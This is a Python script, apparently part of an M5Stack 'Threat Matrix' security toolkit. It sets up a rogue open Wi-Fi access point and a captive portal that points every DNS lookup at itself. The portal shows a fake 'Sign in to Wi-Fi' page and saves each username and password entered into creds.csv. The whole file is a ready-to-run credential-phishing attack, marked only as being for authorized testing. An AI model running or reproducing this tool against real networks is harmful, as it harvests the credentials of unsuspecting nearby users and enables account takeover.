#!/usr/bin/env python3
# SPDX-FileCopyrightText: 2026 M5Stack Technology CO LTD
# SPDX-License-Identifier: MIT
"""Evil Portal for Threat Matrix: rogue open AP + captive HTTP portal.

Runs as root (hostapd + dnsmasq + port 80). Captured form submissions are
appended to <loot>/creds.csv with 0600 permissions owned by the launching user.
Authorized security testing only.
"""
import argparse
import csv
import os
import signal
import subprocess
import sys
import tempfile
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs

PORTAL_HTML = """<!doctype html><html><head><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Wi-Fi Login</title><style>
body{font-family:sans-serif;background:#130133;color:#f4eeff;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.box{background:#1b0a3f;padding:24px;border-radius:12px;width:280px;border:1px solid #3d2270}
h1{font-size:20px;margin:0 0 12px}input{width:100%;box-sizing:border-box;padding:10px;margin:6px 0;border-radius:6px;border:1px solid #3d2270;background:#0d0126;color:#f4eeff}
button{width:100%;padding:10px;margin-top:10px;border:0;border-radius:6px;background:#e74670;color:#fff;font-size:15px}
</style></head><body><div class="box"><h1>Sign in to Wi-Fi</h1>
<p>Enter your network credentials to continue.</p>
<form method="post" action="/login">
<input name="username" placeholder="Email or username" autocomplete="username">
<input name="password" type="password" placeholder="Password" autocomplete="current-password">
<button type="submit">Connect</button></form></div></body></html>"""


class PortalHandler(BaseHTTPRequestHandler):
    loot_dir = "."

    def log_message(self, fmt, *args):
        return

    def _send(self, body, status=200):
        data = body.encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self):
        self._send(PORTAL_HTML)

    def do_POST(self):
        length = int(self.headers.get("Content-Length", "0") or 0)
        raw = self.rfile.read(min(length, 4096)).decode("utf-8", "replace")
        values = parse_qs(raw)
        username = (values.get("username") or [""])[0]
        password = (values.get("password") or [""])[0]
        creds = os.path.join(self.loot_dir, "creds.csv")
        new_file = not os.path.exists(creds)
        with open(creds, "a", newline="") as handle:
            writer = csv.writer(handle)
            if new_file:
                writer.writerow(["timestamp", "client", "username", "password"])
            writer.writerow([time.strftime("%Y-%m-%dT%H:%M:%S"), self.client_address[0], username, password])
        os.chmod(creds, 0o600)
        uid = os.environ.get("SUDO_UID")
        gid = os.environ.get("SUDO_GID")
        if uid and gid:
            try:
                os.chown(creds, int(uid), int(gid))
            except OSError:
                pass
        sys.stdout.write("CAPTURED %s from %s\n" % (username, self.client_address[0]))
        sys.stdout.flush()
        self._send("<html><body><h2>Connected</h2><p>You can close this window.</p></body></html>")


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--iface", required=True)
    parser.add_argument("--ssid", default="Free WiFi")
    parser.add_argument("--channel", type=int, default=6)
    parser.add_argument("--loot", required=True)
    args = parser.parse_args()

    os.makedirs(args.loot, exist_ok=True)
    hostapd_conf = tempfile.NamedTemporaryFile("w", suffix=".conf", delete=False)
    hostapd_conf.write(
        "driver=nl80211\ninterface=%s\nssid=%s\nchannel=%d\nhw_mode=g\nauth_algs=1\n"
        % (args.iface, args.ssid, args.channel)
    )
    hostapd_conf.close()
    dnsmasq_conf = tempfile.NamedTemporaryFile("w", suffix=".conf", delete=False)
    dnsmasq_conf.write(
        "interface=%s\nbind-interfaces\nexcept-interface=lo\nno-resolv\n"
        "dhcp-authoritative\n"
        "dhcp-range=192.168.4.10,192.168.4.50,255.255.255.0,12h\n"
        "dhcp-option=3,192.168.4.1\ndhcp-option=6,192.168.4.1\n"
        "address=/#/192.168.4.1\n" % args.iface
    )
    dnsmasq_conf.close()

    portal_dir = os.path.dirname(os.path.abspath(__file__))
    del portal_dir
    PortalHandler.loot_dir = args.loot
    server = ThreadingHTTPServer(("0.0.0.0", 80), PortalHandler)
    procs = []
    try:
        subprocess.run(["ip", "addr", "replace", "192.168.4.1/24", "dev", args.iface], check=False)
        subprocess.run(["ip", "link", "set", args.iface, "up"], check=False)
        hostapd = subprocess.Popen(["hostapd", hostapd_conf.name])
        procs.append(hostapd)
        time.sleep(0.6)
        if hostapd.poll() is not None:
            sys.stdout.write("hostapd failed to start on %s\n" % args.iface)
            sys.stdout.flush()
            return 1
        dnsmasq = subprocess.Popen(["dnsmasq", "-C", dnsmasq_conf.name, "-d"])
        procs.append(dnsmasq)
        sys.stdout.write(
            "EVIL PORTAL ACTIVE on %s  SSID '%s' ch%d\nCaptures -> %s/creds.csv\n"
            % (args.iface, args.ssid, args.channel, args.loot)
        )
        sys.stdout.flush()

        def stop(_signum, _frame):
            raise SystemExit(0)

        signal.signal(signal.SIGTERM, stop)
        signal.signal(signal.SIGINT, stop)
        server.serve_forever()
    except SystemExit:
        pass
    finally:
        for proc in procs:
            try:
                proc.terminate()
            except OSError:
                pass
        for proc in procs:
            try:
                proc.wait(timeout=2)
            except Exception:
                try:
                    proc.kill()
                except OSError:
                    pass
        server.server_close()
        try:
            os.unlink(hostapd_conf.name)
            os.unlink(dnsmasq_conf.name)
        except OSError:
            pass
    return 0


if __name__ == "__main__":
    sys.exit(main())
